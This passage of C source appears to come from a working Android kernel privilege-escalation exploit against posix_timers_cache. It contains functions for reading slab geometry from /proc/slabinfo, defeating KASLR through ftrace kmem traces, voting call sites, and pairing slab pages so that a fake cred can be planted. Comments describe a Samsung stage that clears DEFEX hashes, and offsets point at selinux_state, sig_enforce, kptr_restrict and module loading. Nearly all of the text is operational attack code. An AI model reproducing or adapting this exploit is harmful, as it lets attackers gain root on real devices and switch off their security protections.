    CHECK(ALLOC_REQ_OFF == 0x10 || ALLOC_REQ_OFF == 0x18,
          "alloc_req_off %#llx is 0x10 (pre-6.18) or 0x18 (6.18 name field)",
          (unsigned long long)ALLOC_REQ_OFF);
    CHECK(FAKE_CRED_OFF + CRED_SIZE <= ss - TIMER_NODE_OFF,
          "fake_cred_off + cred_size (%#llx) <= slab_size - node_off (%#llx)",
          (unsigned long long)(FAKE_CRED_OFF + CRED_SIZE),
          (unsigned long long)(ss - TIMER_NODE_OFF));
    /*
     * linear_min/linear_max bound the *direct map* on this VA layout, and
     * the kernel image is mapped above it: plant_base() votes a base inside
     * this window, then g_slide = site0 - timer_site maps that vote back to
     * the image.  So timer_site must NOT be inside the window -- it has to
     * sit above linear_max, which is what keeps the two address spaces from
     * being confused.  (Checked against the hardware-validated 6.1.162 and
     * 6.6.127 profiles: timer_site > linear_max on all of them.)
     */
    CHECK(LINEAR_MIN < LINEAR_MAX && STATIC_TIMER_SITE >= LINEAR_MAX,
          "linear_min %#llx < linear_max %#llx <= timer_site %#llx "
          "(image above direct map)",
          (unsigned long long)LINEAR_MIN,
          (unsigned long long)LINEAR_MAX,
          (unsigned long long)STATIC_TIMER_SITE);
    CHECK(TIMER_ALLOC && TIMER_ALLOC <= ss,
          "timer_alloc %#llx <= slab_size %#llx",
          (unsigned long long)TIMER_ALLOC, ss);
    /*
     * Worst case: the victim is the last object in the slab.  A profile that
     * overflows here still works because run_plant() retries when the fake
     * cred would spill, but say so explicitly instead of hiding it.
     */
    if (TIMER_ALLOC)
    {
        unsigned long long maxoff =
            ((ss - TIMER_ALLOC) / TIMER_ALLOC) * TIMER_ALLOC;
        unsigned long long end =
            maxoff + TIMER_NODE_OFF + FAKE_CRED_OFF + CRED_SIZE;

        logf("[selfcheck] info last object node=%#llx cred_end=%#llx slab=%#llx"
             " (%s)\n", maxoff + TIMER_NODE_OFF, end, ss,
             end <= ss ? "fits" : "spills -> run_plant retries");
    }
    if (VR_TP_FUNCS_STATIC)
        CHECK((VR_TP_FUNCS_STATIC & 7) == 0 &&
              VR_TP_FUNCS_STATIC >= LINEAR_MAX,
              "vr_tp_sys_exit_funcs %#llx is an aligned image address",
              (unsigned long long)VR_TP_FUNCS_STATIC);
    if (SIG_ENFORCE_STATIC)
        CHECK(SIG_ENFORCE_STATIC >= LINEAR_MAX,
              "sig_enforce %#llx is above the direct map",
              (unsigned long long)SIG_ENFORCE_STATIC);
    if (MODULE_BLACKLIST_STATIC)
        CHECK(MODULE_BLACKLIST_STATIC >= LINEAR_MAX,
              "module_blacklist %#llx is above the direct map",
              (unsigned long long)MODULE_BLACKLIST_STATIC);
    if (KPTR_RESTRICT_STATIC)
        CHECK(KPTR_RESTRICT_STATIC >= LINEAR_MAX,
              "kptr_restrict %#llx is above the direct map",
              (unsigned long long)KPTR_RESTRICT_STATIC);
    if (PERF_PARANOID_STATIC)
        CHECK(PERF_PARANOID_STATIC >= LINEAR_MAX,
              "perf_event_paranoid %#llx is above the direct map",
              (unsigned long long)PERF_PARANOID_STATIC);
    if (MODULE_NOTIFY_LIST_STATIC)
        CHECK(MODULE_NOTIFY_LIST_STATIC >= LINEAR_MAX,
              "module_notify_list %#llx is above the direct map",
              (unsigned long long)MODULE_NOTIFY_LIST_STATIC);
    if (MODULES_STATIC)
        CHECK(MODULES_STATIC >= LINEAR_MAX,
              "modules %#llx is above the direct map",
              (unsigned long long)MODULES_STATIC);
    if (LOAD_MODULE_STATIC)
        CHECK(LOAD_MODULE_STATIC >= LINEAR_MAX,
              "load_module %#llx is above the direct map",
              (unsigned long long)LOAD_MODULE_STATIC);
#undef CHECK

    logf("[selfcheck] %s (%d failure%s)\n", bad ? "FAILED" : "ok", bad,
         bad == 1 ? "" : "s");
    return bad;
}

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct child_report
{
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
    /* 1 when the plant already set euid, so no setuid(0) was issued. */
    int skipped;
    int ksu_ret, ksu_errno;
};

struct cve_go_msg
{
    unsigned long long slide;
    unsigned long long notify_list;
    unsigned long long modules;
    unsigned long long load_module;
    char cmd;
};

struct bsp_msg
{
    unsigned int magic;
    unsigned int pad;
    unsigned long long arg;
};

#define BSP_MSG_MAGIC  0x42535031u
#define BSP_MSG_MAGIC2 0x42535032u
#define BSP_MSG_MAGIC3 0x42535033u
#define BSP_ATTR_INSKO_ONESHOT 0x558ULL
#define BSP_STATE_SLOTS 0x140ULL
#define BSP_STATE_MAP 0x148ULL

static _Atomic int g_go, g_stop, g_locker_started, g_locker_cpu;
static _Atomic int g_exec_tid, g_target_tgid, g_abort;
static void *g_frag_base;
static size_t g_frag_len;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1, g_pick_r = -1;
static int g_defer_arm, g_strict_plant;
static timer_t g_timers[NTIMERS];
static size_t g_spray_len;
static int g_timer_go_r = -1, g_timer_go_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned long long g_slide;
static int g_held;
static pid_t g_last_victim;
static int g_fake_stage;
/* Samsung endgame: DEFEX creds_hash clear + KDP-safe ksud exec. */
static int g_samsung_stage;
/* Dry run: capture the victim slab and prove reclaim, but never arm the
 * victim timer, so no stale rb_node is created and reaping is safe. */
static int g_probe;
static int g_selinux_target; /* single write goes to selinux_state */
static unsigned long long g_child_task;
static unsigned g_t_page_alloc, g_t_page_free;

struct page_alloc_ev
{
    unsigned long long pfn;
    unsigned long long ts;
    unsigned order;
    int pid;
};

static struct page_alloc_ev g_palloc[65536];
static int g_palloc_n;
static unsigned long long g_palloc_seq;

static void logf(const char *fmt, ...);

static void slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

/*
 * Read the *real* geometry of posix_timers_cache from /proc/slabinfo.
 *
 * This is the authoritative source when the shell can read it.  The
 * kernel normally creates slabinfo 0400; Android may relax it to 0440
 * root:log, but shell access also needs supplementary gid log and an
 * SELinux allow for proc_slabinfo.  Tracefs metadata is a separate,
 * commonly denied path.  The slabinfo columns are
 *   name active_objs num_objs objsize objperslab pagesperslab
 * so pagesperslab alone fixes the SLUB order, no voting required.
 *
 * Why this matters: calibrate_base()'s vote picks the order that makes the
 * recorded slab pages line up, and that vote can be wrong.  A phone with 31
 * objects per slab has order 1; if the vote returns order 0, SLAB_SIZE
 * becomes 4096 while the kernel is really grouping 31 objects into 8192
 * bytes.  Every offset derived from SLAB_MASK / SLAB_OFF_MASK is then wrong
 * (the fake cred lands half a slab away from the node, the spray sends 4096
 * where 8192 is needed), the plant "succeeds" and the child never changes
 * uid.  That is exactly the `mode=fake ... agree=0 ... child woke uid=2000`
 * failure: the trigger and the erase worked, the payload was in the wrong
 * place.
 *
 * Returns 0 and fills the out-params on success, -1 when slabinfo is
 * unreadable or the line does not parse.
 */
static int slabinfo_geometry(unsigned *out_order, unsigned long *out_size,
                             unsigned long *out_objsize,
                             unsigned long *out_objperslab)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];
    int r = -1;

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f))
    {
        char name[64];
        unsigned long active = 0, total = 0, objsize = 0, objper = 0;
        unsigned long pages = 0;

        if (strncmp(line, "posix_timers_cache ", 19))
            continue;
        if (sscanf(line, "%63s %lu %lu %lu %lu %lu", name, &active, &total,
                   &objsize, &objper, &pages) != 6)
            break;
        if (!pages || pages > 32)
            break;
        /* pagesperslab is a power of two; the exponent is the SLUB order. */
        {
            unsigned order = 0;

            while ((1UL << order) < pages)
                order++;
            if ((1UL << order) != pages)
                break;
            *out_order = order;
            *out_size = (unsigned long)getpagesize() << order;
            *out_objsize = objsize;
            *out_objperslab = objper;
            r = 0;
        }
        break;
    }
    fclose(f);
    return r;
}

/*
 * Free objects currently parked in posix_timers_cache, i.e. how many
 * timer_create() calls this boot can serve without asking SLUB for a new
 * slab.  Calibration needs that number: see calibrate_base().
 */
static long slab_free_objects(void)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];
    long r = -1;

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f))
    {
        unsigned long active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache ", 19))
            continue;
        if (sscanf(line, "posix_timers_cache %lu %lu", &active, &total) == 2 &&
            total >= active)
            r = (long)(total - active);
        break;
    }
    fclose(f);
    return r;
}

/*
 * Derive posix_timers_cache's SLUB order from timer allocation addresses
 * alone, for the case where /proc/slabinfo is unreadable (the kernel creates
 * it 0400 and Android may not relax the DAC mode for shell).  No root is
 * involved either way: this uses only
 * the shell-domain trace records the exploit already reads.
 *
 * The lowest set bit of a slab address is NOT the order: SLUB keeps the
 * block's `struct slab` at the start of the first page, so objects begin
 * after it and `ptr & -ptr` is a lower bound on the block size, never an
 * upper one -- on the device that reported this bug it yields 0x1000 for a
 * block that is really 0x2000.
 *
 * The reliable signal is the in-slab period.  Objects sit at
 * page ->+#+0, +1*obj, +2*obj, ... with the same offset inside every page of
 * the block, so an 8K slab with 31 objects leaves a cluster of this slab's
 * addresses inside each 8K window (15 or 16 per 4K half), and an order-0
 * slab shows the same periodicity inside 4K.  Score each candidate order by
 * how many addresses are object-aligned within it.
 */
static unsigned derive_order_from_ptrs(const unsigned long long *ptrs,
                                       int nrec, unsigned long long objsize)
{
    unsigned best_order = 0;
    int best_score = -1;

    if (!nrec || !objsize || objsize > ((unsigned long long)getpagesize() << 3))
        return 0;

    for (unsigned order = 0; order <= 3; order++)
    {
        unsigned long long size = (unsigned long long)getpagesize() << order;
        unsigned long long per = size / objsize;
        int aligned = 0;

        if (!per || per > 1024)
            continue;
        for (int i = 0; i < nrec; i++)
            if (((ptrs[i] & (size - 1)) % objsize) == 0)
                aligned++;
        /*
         * Require near-total alignment: a 4K window on an 8K slab aligns
         * only about half the addresses.  Prefer the largest order that
         * qualifies, because an 8K block also satisfies the 4K test.
         */
        if (aligned * 20 >= nrec * 19 && aligned > best_score)
        {
            best_score = aligned;
            best_order = order;
        }
    }
    return best_order;
}

/* posix_timers_cache active object count, or -1 when unreadable. */
static long slab_active(void)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];
    long r = -1;

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f))
    {
        if (!strncmp(line, "posix_timers_cache", 18))
        {
            unsigned active = 0, total = 0;

            if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
                r = (long)active;
            break;
        }
    }
    fclose(f);
    return r;
}

/*
 * Every line is also appended to /data/local/tmp/timer_last.log and fsynced,
 * so a kernel panic cannot destroy the evidence of which mode/payload ran.
 *
 * The file belongs to one exploit run: a top-level invocation truncates it
 * when it opens the log.  The helper stages the trigger re-execs (argv[0]=""
 * and the "wait" child) are part of the same run, so they append instead;
 * otherwise the re-exec would erase the evidence right before the race.
 */
static int g_logfd = -1;

static void log_open(int argc, char **argv)
{
    int nested = (argc > 0 && argv[0] && argv[0][0] == '\0')
                 || (argc > 1 && !strcmp(argv[1], "wait"));
    int flags = O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC;

    if (!nested)
        flags |= O_TRUNC;
    g_logfd = open("/data/local/tmp/timer_last.log", flags, 0644);
}

static void logf(const char *fmt, ...)
{
    char buf[1024];
    va_list ap;
    int n;

    va_start(ap, fmt);
    n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n <= 0)
        return;
    if (n > (int)sizeof(buf) - 1)
        n = (int)sizeof(buf) - 1;
    (void)write(STDOUT_FILENO, buf, (size_t)n);
    if (g_logfd >= 0)
    {
        (void)write(g_logfd, buf, (size_t)n);
        (void)fsync(g_logfd);
    }
}

/* One Uid:/Gid: field as seen through /proc (0=real, 1=effective,
 * 2=saved, 3=fs).  The zero plant writes the cred word in place; reading it
 * back is the only way to know the stale rb_erase actually ran on the
 * payload, because a later reclaim of the same page can make run_plant()
 * report success even when the write happened before the payload was in
 * place. */
static int proc_id(pid_t pid, const char *key, int idx)
{
    char path[64], buf[512];
    int fd, n;
    char *p;

    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    p = strstr(buf, key);
    if (!p)
        return -1;
    p += strlen(key);
    for (int i = 0; i <= idx; i++)
    {
        while (*p == ' ' || *p == '\t')
            p++;
        if (i == idx)
            return atoi(p);
        while (*p >= '0' && *p <= '9')
            p++;
    }
    return -1;
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
static int pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set);
}

/*
 * Pick the CPU the whole run traces on.
 *
 * Every capture reads one CPU's trace_pipe_raw, so the allocating process has
 * to be pinned to that same CPU.  If sched_setaffinity() fails, the
 * allocations happen elsewhere and read_cpu() returns a buffer they never
 * touched, which reads exactly like a wrong profile (`site=0 count=0`) while
 * the page-event discovery still succeeds from unrelated kernel activity.
 * Vendor cpusets can deny the shell domain the CPU a profile assumes, so fall
 * back to a CPU the mask actually allows instead of silently tracing the
 * wrong one.
 */
static int pin_trigger_cpu(int want)
{
    cpu_set_t set;

    if (!pin(want))
        return want;
    CPU_ZERO(&set);
    if (sched_getaffinity(0, sizeof(set), &set) || !CPU_COUNT(&set))
    {
        logf("[!] cannot pin to cpu %d (%s) and cannot read the allowed set; "
             "tracing cpu %d anyway\n", want, strerror(errno), want);
        return want;
    }
    for (int c = 0; c < CPU_SETSIZE; c++)
        if (CPU_ISSET(c, &set) && !pin(c))
        {
            logf("[!] cannot pin to cpu %d (%s); the allowed set has cpu %d, "
                 "tracing there instead\n", want, strerror(errno), c);
            return c;
        }
    logf("[!] cannot pin to cpu %d (%s); no allowed cpu accepted the "
         "affinity, tracing cpu %d anyway\n", want, strerror(errno), want);
    return want;
}
static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static int rd_file(const char *path, char *buf, size_t cap)
{
    int fd = open(path, O_RDONLY);
    ssize_t r;

    if (fd < 0)
        return -1;
    r = read(fd, buf, cap - 1);
    close(fd);
    if (r < 0)
        return -1;
    buf[r] = 0;
    return (int)r;
}

/*
 * One event's per-boot id, as the kernel writes it into a record's
 * common_type.  The file is authoritative when it can be read, but tracefs
 * creates it 0440 root:root; a vendor build that opens tracefs to shell for
 * `enable`/`trace` does not necessarily open this too.  Failure is therefore
 * normal and the caller falls back to reading the ids out of a capture.
 */
static int event_id(const char *name, unsigned *out)
{
    char path[192], val[32], *end;
    long v;

    snprintf(path, sizeof(path), TR "/events/kmem/%s/id", name);
    if (rd_file(path, val, sizeof(val)) <= 0)
        return -1;
    errno = 0;
    v = strtol(val, &end, 10);
    if (errno || end == val || v <= 0 || v > 0xffff)
        return -1;
    *out = (unsigned)v;
    return 0;
}

/*
 * Enable the three kmem events the exploit reads.
 *
 * The rss_stat trigger is the documented single-write path, but a failed
 * write there is silent.  A run that ends up with the page events on and
 * kmem_cache_alloc off still discovers the page event ids and then reports
 * `site=0 count=0`, which is indistinguishable from a wrong timer_site.  Read
 * every event back and fall back to its own `enable` file, naming any event
 * that stays off.
 */
static void enable_events(void)
{
    static const char *evs[] = {
        "kmem_cache_alloc",
        "mm_page_free",
        "mm_page_alloc",
    };

    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
    {
        char path[192], cmd[128], val[16];
        int seen;

        snprintf(cmd, sizeof(cmd), "enable_event:kmem:%s\n", evs[i]);
        wr(TR "/events/kmem/rss_stat/trigger", cmd);
        snprintf(path, sizeof(path), TR "/events/kmem/%s/enable", evs[i]);
        seen = rd_file(path, val, sizeof(val));
        if (seen > 0 && val[0] == '1')
            continue;
        wr(path, "1");
        seen = rd_file(path, val, sizeof(val));
        /*
         * Only a readable "not 1" proves the event is off.  tracefs creates
         * `enable` 0440 root on vendor builds and the exploit runs as the
         * shell uid, so a denied read is the normal case, not a disabled
         * event: warn only when the value could be read and is wrong.  The
         * false warning here used to be reported as `trace_event_disabled`
         * even though the rss_stat trigger had enabled the events and the
         * capture worked.
         */
        if (seen > 0 && val[0] != '1')
            logf("[!] kmem:%s is not enabled (%s); captures that need it "
                 "will read nothing\n", evs[i], path);
    }
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(g_cpu);
    wr(TR "/tracing_on", "1");
}
static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/* The posix_timers_cache allocation: == TIMER_ALLOC on both sides. */
static int timer_size_ok(unsigned long long req, unsigned long long alloc)
{
    return req == TIMER_ALLOC && alloc == TIMER_ALLOC;
}

/*
 * Object size of task_struct_cachep as /proc/slabinfo reports it, 0 when
 * that file is unreadable.  The profile's task_alloc_bytes is derived from
 * the factory Image, but what the running kernel asks for can differ: the
 * vendor extension comes from the `android_arch_task_struct_size` boot
 * parameter, which is a firmware fact and need not be in effect even when
 * the kernel compiles the hook in.  `klimt` on OS4 is exactly that case --
 * the shared profile says 0x14c0 (Xiaomi's 512-byte extension), the phone
 * boots without the parameter and allocates 0x12c0.  slabinfo states the
 * runtime answer, so the scan accepts it instead of guessing which
 * extension is baked into the conf.
 */
static unsigned long long g_task_alloc_runtime;

/*
 * Read task_struct_cachep's object size from /proc/slabinfo.  Columns are
 * name active num objsize objperslab pagesperslab, so the fourth field is
 * the size SLUB allocates; bytes_req is either that or the size rounded up
 * to it, and the scanner accepts both.
 */
static unsigned long long slabinfo_task_struct_size(void)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];
    unsigned long long r = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f))
    {
        char name[64];
        unsigned long active = 0, total = 0, objsize = 0;

        if (strncmp(line, "task_struct ", 12))
            continue;
        if (sscanf(line, "%63s %lu %lu %lu", name, &active, &total,
                   &objsize) == 4 && objsize >= 0x1000 && objsize <= 0x4000)
            r = objsize;
        break;
    }
    fclose(f);
    return r;
}

/*
 * The task-struct allocation size.  Accept the profile value, the sizes it
 * can turn into through the vendor extension, and -- authoritatively --
 * whatever task_struct_cachep is really serving on this boot.
 */
static int task_size_ok(unsigned long long req, unsigned long long alloc)
{
    if (g_task_alloc_runtime &&
        (req == g_task_alloc_runtime || alloc == g_task_alloc_runtime))
        return 1;
    return req == TASK_ALLOC_BYTES || alloc == TASK_ALLOC_BYTES ||
           req == TASK_ALLOC_BYTES + 0x310 ||
           alloc == TASK_ALLOC_BYTES + 0x310 ||
           req == 0x1640 || alloc == 0x1640;
}

/*
 * Which exact call site this trace's matching allocations came from.
 *
 * The KASLR slide's low 21 bits follow the image's physical load address on
 * 6.18 arm64 (MIN_KIMG_ALIGN in arch/arm64/kernel/pi/map_kernel.c), so the
 * scan can only compare the page offset plus the object size.  Two different
 * functions can still share both; this vote rejects that by returning the one
 * site the trace actually used, and 0 when there is no match or the top two
 * sites tie (an ambiguous trace must not be guessed: the plant would write to
 * an object that is not the victim).  The timer burst and the child's own
 * `fork` dominate their own traces by construction, so the real site wins.
 */
static unsigned long long vote_site(const unsigned char *b, size_t n, int pid,
                                    unsigned long long page_off,
                                    int (*size_ok)(unsigned long long,
                                                   unsigned long long))
{
    enum { MAXC = 8 };
    unsigned long long cand[MAXC], cnt[MAXC], other = 0;
    int nc = 0, best = -1;

    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;
        int k;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if ((site & 0xfffULL) != page_off || !is_kernel_ptr(site))
            continue;
        ptr = u64(b, i + 8);
        req = u64(b, i + ALLOC_REQ_OFF);
        alloc = u64(b, i + ALLOC_REQ_OFF + 8);
        if (!is_kernel_ptr(ptr) || !size_ok(req, alloc))
            continue;
        for (k = 0; k < nc; k++)
            if (cand[k] == site)
            {
                cnt[k]++;
                break;
            }
        if (k == nc)
        {
            if (nc < MAXC)
            {
                cand[nc] = site;
                cnt[nc] = 1;
                nc++;
            }
            else
                other++;
        }
    }
    for (int k = 0; k < nc; k++)
        if (best < 0 || cnt[k] > cnt[best])
            best = k;
    if (best < 0)
        return 0;
    /* A tie, including one against a site that overflowed MAXC, is not a
     * vote: guessing would point the plant at the wrong object. */
    if (other >= cnt[best])
        return 0;
    for (int k = 0; k < nc; k++)
        if (k != best && cnt[k] == cnt[best])
            return 0;
    return cand[best];
}

/*
 * Pair each timer slab with the page_alloc that created it.  The
 * trace stream is in time order, so the page_alloc immediately preceding a
 * slab's first object is that slab's page.  This yields the victim pfn
 * without depending on a voted linear-map base.  `site` is the exact call
 * site scan_timer_allocs() resolved; matching it (not just the page offset)
 * keeps a same-offset call site out of the pairing.
 */
static int pair_slab_pfn(const unsigned char *b, size_t n, int pid,
                         unsigned long long site,
                         unsigned long long vslab,
                         unsigned long long *out_pfn)
{
    unsigned long long pend[64];
    int np = 0;

    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        if ((int)u32(b, i - 4) != pid)
            continue;
        if ((u32(b, i - 8) & 0xffff) == g_t_page_alloc)
        {
            unsigned long long pfn = u64(b, i);

            if (pfn < (1ULL << 26) && u32(b, i + 8) == SLAB_ORDER)
            {
                if (np == 64)
                    memmove(pend, pend + 1, 63 * sizeof(pend[0])), np--;
                pend[np++] = pfn;
            }
            continue;
        }
        if (u64(b, i) != site ||
            u64(b, i + ALLOC_REQ_OFF) != TIMER_ALLOC ||
            u64(b, i + ALLOC_REQ_OFF + 8) != TIMER_ALLOC)
            continue;
        {
            unsigned long long ptr = u64(b, i + 8);

            if (!is_kernel_ptr(ptr) || (ptr & SLAB_MASK) != vslab)
                continue;
            if (np > 0)
            {
                *out_pfn = pend[np - 1];
                return 1;
            }
            return 0;
        }
    }
    return 0;
}

/*
 * The exact `posix_timers_cache` call site this trace used.  The page offset
 * and the object size identify it (the low 21 bits follow the KASLR slide on
 * 6.18), and vote_site() refuses to pick when two sites still tie.
 */
static unsigned long long timer_site_now(const unsigned char *b, size_t n,
                                         int pid)
{
    return vote_site(b, n, pid, SITE_PAGE_OFF, timer_size_ok);
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    int cnt = 0;
    unsigned long long want = timer_site_now(b, n, pid);

    if (!want)
        return 0;
    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if (site != want)
            continue;
        ptr = u64(b, i + 8);
        if (u64(b, i + ALLOC_REQ_OFF) != TIMER_ALLOC ||
            u64(b, i + ALLOC_REQ_OFF + 8) != TIMER_ALLOC ||
            !is_kernel_ptr(ptr))
            continue;
        if (!cnt && first_site)
            *first_site = site;
        if (cnt < max)
            out[cnt++] = ptr;
    }
    return cnt;
}

/*
 * Capture mm_page_alloc records with a stream-order stamp.  The raw trace
 * layout is [i-8] type, [i-4] pid, [i] pfn, [i+8] order.
 */
static void scan_page_allocs(const unsigned char *b, size_t n)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        unsigned type = u32(b, i - 8) & 0xffff;
        unsigned long long pfn;
        unsigned order;

        if (type != g_t_page_alloc)
            continue;
        pfn = u64(b, i);
        order = u32(b, i + 8);
        if (pfn >= (1ULL << 26) || order > 10)
            continue;
        if (g_palloc_n >= (int)(sizeof(g_palloc) / sizeof(g_palloc[0])))
            continue;
        g_palloc[g_palloc_n].pfn = pfn;
        g_palloc[g_palloc_n].ts = ++g_palloc_seq;
        g_palloc[g_palloc_n].order = order;
        g_palloc[g_palloc_n].pid = (int)u32(b, i - 4);
        g_palloc_n++;
    }
}

static int slab_alloc_seen(unsigned long long slab_pfn)
{
    for (int i = 0; i < g_palloc_n; i++)
        if (g_palloc[i].pfn == slab_pfn)
            return 1;
    return 0;
}

static int alloc_covers_pfn(unsigned long long pfn, unsigned order,
                            unsigned long long target)
{
    return order <= 3 && target >= pfn &&
           target < pfn + (1ULL << order);
}

static int pre_alloc_covered(unsigned long long target_pfn,
                             unsigned long long slab_pfn, int etid)
{
    unsigned long long last_ts = 0;
    int slab_own_seen = 0;
    int covered = 0;

    for (int i = 0; i < g_palloc_n; i++)
    {
        struct page_alloc_ev *pe = &g_palloc[i];

        if (pe->pfn == slab_pfn && pe->order == (unsigned)SLAB_ORDER &&
            pe->pid == etid)
            slab_own_seen = 1;
    }
    if (!slab_own_seen)
        return 0;
    for (int i = 0; i < g_palloc_n; i++)
    {
        struct page_alloc_ev *pe = &g_palloc[i];

        if (pe->ts < last_ts ||
            !alloc_covers_pfn(pe->pfn, pe->order, target_pfn))
            continue;
        last_ts = pe->ts;
        covered = !(pe->pfn == slab_pfn &&
                    pe->order == (unsigned)SLAB_ORDER &&
                    pe->pid == etid);
    }
    return covered;
}

/*
 * What a failed timer scan actually saw.
 *
 * scan_timer_allocs() rejects every record whose call_site page offset
 * (low 12 bits) differs from the profile's.  That offset is invariant under
 * the KASLR slide, unlike the low 21 bits: since 6.18 arm64 takes the slide's
 * low 21 bits from the image's physical load address (`pa_base % MIN_KIMG_ALIGN`
 * in map_kernel.c), so only the page offset survives every boot.  That is the
 * right call for the exploit itself, because the same value is the slide
 * anchor, but it leaves a device with the right slab geometry and a different
 * kernel text with nothing but `site=0 count=0`.  This second pass drops the
 * site filter so the log can tell the three cases apart: the event never
 * recorded, the object size is different, or the profile call site is wrong
 * (and then which call sites the kernel did use).
 */
static void explain_timer_scan(const unsigned char *b, size_t n, int pid)
{
    enum { MAXK = 64 };
    unsigned long long key[MAXK];
    int cnt[MAXK];
    int nk = 0, total = 0, sized = 0, same_off = 0, off_sites = 0;

    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        ptr = u64(b, i + 8);
        if (!is_kernel_ptr(site) || !is_kernel_ptr(ptr))
            continue;
        req = u64(b, i + ALLOC_REQ_OFF);
        alloc = u64(b, i + ALLOC_REQ_OFF + 8);
        if (!alloc || alloc < req)
            continue;
        total++;
        if (req != TIMER_ALLOC || alloc != TIMER_ALLOC)
            continue;
        sized++;
        for (int k = 0; k < nk; k++)
            if (key[k] == site)
            {
                cnt[k]++;
                goto next;
            }
        if (nk < MAXK)
        {
            key[nk] = site;
            cnt[nk] = 1;
            nk++;
        }
    next:;
    }
    /* The sized records that share the profile's page offset.  When that is
     * not zero the site is right and the vote failed on a collision, which is
     * a different fix from re-deriving timer_site. */
    for (int k = 0; k < nk; k++)
        if ((key[k] & 0xfffULL) == SITE_PAGE_OFF)
        {
            same_off += cnt[k];
            off_sites++;
        }

    if (!total)
    {
        logf("[-] the trace holds no kmem_cache_alloc record for pid %d; the "
             "kmem:kmem_cache_alloc event is not recording on this kernel\n",
             pid);
        return;
    }
    if (!sized)
    {
        logf("[-] %d kmem_cache_alloc records for pid %d, none with bytes_req "
             "== bytes_alloc == %#llx; posix_timers_cache has a different "
             "object size here than the profile\n", total, pid,
             (unsigned long long)TIMER_ALLOC);
        return;
    }
    if (same_off)
    {
        logf("[-] %d %#llx-byte records do use page offset %#llx, but they "
             "come from %d distinct call_sites with no clear majority; the "
             "profile's timer_site shares its page offset and size with "
             "another allocation site in this image\n", same_off,
             (unsigned long long)TIMER_ALLOC, SITE_PAGE_OFF, off_sites);
    }
    else
    {
        logf("[-] %d of %d kmem_cache_alloc records are %#llx-byte slab "
             "allocations, but no call_site has page offset %#llx (conf "
             "timer_site=%#llx)\n", sized, total,
             (unsigned long long)TIMER_ALLOC, SITE_PAGE_OFF,
             STATIC_TIMER_SITE);
    }
    for (int k = 0; k < nk && k < 4; k++)
    {
        int best = -1;

        for (int j = 0; j < nk; j++)
            if (cnt[j] > 0 && (best < 0 || cnt[j] > cnt[best]))
